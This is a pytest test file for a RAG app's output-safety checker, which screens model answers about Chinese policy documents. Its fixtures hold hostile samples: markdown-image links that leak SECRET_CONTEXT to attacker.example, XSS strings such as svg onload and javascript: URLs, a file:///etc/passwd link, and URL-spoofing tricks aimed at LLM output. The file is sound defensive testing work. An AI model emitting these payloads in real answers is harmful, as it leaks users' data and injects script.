from __future__ import annotations

import pytest

from app.rag.output_safety import inspect_model_output, is_safe_external_url

ALLOWED = ("https://www.sc.gov.cn/policy/1.html", "http://example.gov/a?b=1&c=2")


@pytest.mark.parametrize(
    "text",
    [
        "根据《办法》第三条，三年内不得参与评价。",
        "比例<5%且>3%，补助上限为500万元。",
        "A类企业＜img＞全角字符不会被浏览器解析为标签。",
        "详见 https://www.sc.gov.cn/policy/1.html。",
        "详见 https://www.sc.gov.cn/policy/1.html.",
        "详见（https://www.sc.gov.cn/policy/1.html）",
        "详见 (https://www.sc.gov.cn/policy/1.html)",
        "[原文](https://www.sc.gov.cn/policy/1.html)",
        "[原文](<https://www.sc.gov.cn/policy/1.html>)",
        "<https://www.sc.gov.cn/policy/1.html>",
        "参见 http://example.gov/a?b=1&c=2，以及第二条。",
        "[跳到条款](#article-3)",
        "联系邮箱 policy@sc.gov.cn。",
        "",
    ],
)
def test_benign_answers_pass(text: str) -> None:
    report = inspect_model_output(text, ALLOWED)
    assert report.safe, report.as_dict()


@pytest.mark.parametrize(
    ("text", "kind"),
    [
        ("![s](//attacker.example/p.png?d=SECRET_CONTEXT)", "markdown_image"),
        ("![s](//attacker.example/p.png?d=SECRET_CONTEXT)", "protocol_relative_url"),
        ("![s](https://www.sc.gov.cn/policy/1.html)", "markdown_image"),
        # Not an image in CommonMark/marked ("!" then a link); still rejected
        # because the link target is relative.
        ("! [s](x)", "relative_link_target"),
        ("![a [nested] label](https://evil.example/x.png)", "markdown_image"),
        ("收入a<b and c>d时", "html_markup"),
        ("<div 且>\n内容", "html_markup"),
        ("<img src=//a.cn/x>", "html_markup"),
        ("<IMG SRC='https://a.cn/x'", "html_markup"),
        ("<svg/onload=alert(1)>", "html_markup"),
        ("<a href='https://evil.example'>x</a>", "html_markup"),
        ("<!-- hidden -->", "html_markup"),
        ("<details><summary>x</summary></details>", "html_markup"),
        ("[a][r]\n\n[r]: https://evil.example/x", "markdown_reference_definition"),
        ("   [r]: //evil.example/x", "markdown_reference_definition"),
        ("[x](javascript:alert(1))", "dangerous_url_scheme"),
        ("[x](JaVaScRiPt:alert(1))", "dangerous_url_scheme"),
        ("[x](  javascript:alert(1))", "dangerous_url_scheme"),
        # Whitespace splits the destination; still rejected, as a relative target.
        ("[x](java\tscript:alert(1))", "relative_link_target"),
        ("[x](data:text/html;base64,PHNjcmlwdD4=)", "dangerous_url_scheme"),
        ("<vbscript:msgbox>", "dangerous_url_scheme"),
        ("[x](file:///etc/passwd)", "dangerous_url_scheme"),
        ("[x](//evil.example/x)", "protocol_relative_url"),
        ("[x](\\\\evil.example\\x)", "protocol_relative_url"),
        ("访问//evil.example/p?d=1", "protocol_relative_url"),
        ("[x](/api/admin/users)", "relative_link_target"),
        ("[x](mailto:a@evil.example)", "url_not_in_citations"),
        ("https://evil.example/x?d=SECRET", "url_not_in_citations"),
        ("https://www.sc.gov.cn.evil.example/policy/1.html", "url_not_in_citations"),
        ("https://www.sc.gov.cn/policy/1.html@evil.example", "url_not_in_citations"),
        ("https://www.sc.gov.cn/policy/1.html/../../x", "url_not_in_citations"),
        ("https://www.sc.gov.cn/policy/1.html?d=SECRET", "url_not_in_citations"),
        ("ftp://evil.example/x", "url_not_in_citations"),
        ("见 www.evil.example/x", "url_not_in_citations"),
        ("<https://evil.example/x>", "url_not_in_citations"),
        ("[原文](https://www.sc.gov.cn/policy/2.html)", "url_not_in_citations"),
    ],
)
def test_malicious_answers_are_reported(text: str, kind: str) -> None:
    report = inspect_model_output(text, ALLOWED)
    assert not report.safe
    assert kind in report.kinds, report.as_dict()


def test_unsafe_allowed_urls_are_not_trusted() -> None:
    # A citation whose stored URL is not absolute http(s) cannot whitelist itself.
    for bad in ("javascript:alert(1)", "//evil.example/x", "/relative"):
        report = inspect_model_output(f"[原文]({bad})", (bad,))
        assert not report.safe


def test_report_is_bounded_and_serialisable() -> None:
    text = "".join(f"![x](//e{i}.example/{'a' * 500}) " for i in range(40))
    report = inspect_model_output(text, ())
    payload = report.as_dict()
    assert payload["safe"] is False
    assert payload["policy"] == "output-safety-v2"
    assert len(payload["violations"]) == 10
    assert all(len(item["excerpt"]) <= 80 for item in payload["violations"])


@pytest.mark.parametrize(
    ("url", "expected"),
    [
        ("https://www.sc.gov.cn/policy/1.html", True),
        ("http://example.gov", True),
        ("HTTPS://EXAMPLE.GOV/x", True),
        ("//example.gov/x", False),
        ("/policy/1.html", False),
        ("javascript:alert(1)", False),
        ("data:image/png;base64,AAAA", False),
        ("https://user:pw@example.gov/x", False),
        ("https://example.gov@evil.example/x", False),
        (" https://example.gov", False),
        ("https://exa\nmple.gov", False),
        ("https://example.gov/" + chr(0x202E) + "x", False),
        ("https:\\\\evil.example", False),
        ("https://", False),
        ("", False),
    ],
)
def test_is_safe_external_url(url: str, expected: bool) -> None:
    assert is_safe_external_url(url) is expected


def _corpus() -> dict[str, list[str]]:
    import json
    from pathlib import Path

    path = Path(__file__).resolve().parents[1] / "fixtures" / "output_safety_corpus.json"
    return json.loads(path.read_text("utf-8"))  # type: ignore[no-any-return]


def test_corpus_legitimate_answers_are_not_refused() -> None:
    """Regression set for false refusals (checked against marked by
    scripts/audit/output_safety_differential.py)."""

    corpus = _corpus()
    refused = [
        text
        for text in corpus["legitimate"]
        if not inspect_model_output(text, corpus["allowed_urls"]).safe
    ]
    assert refused == []


def test_corpus_adversarial_outputs_are_all_rejected() -> None:
    corpus = _corpus()
    accepted = [
        text
        for text in corpus["adversarial"]
        if inspect_model_output(text, corpus["allowed_urls"]).safe
    ]
    assert accepted == []
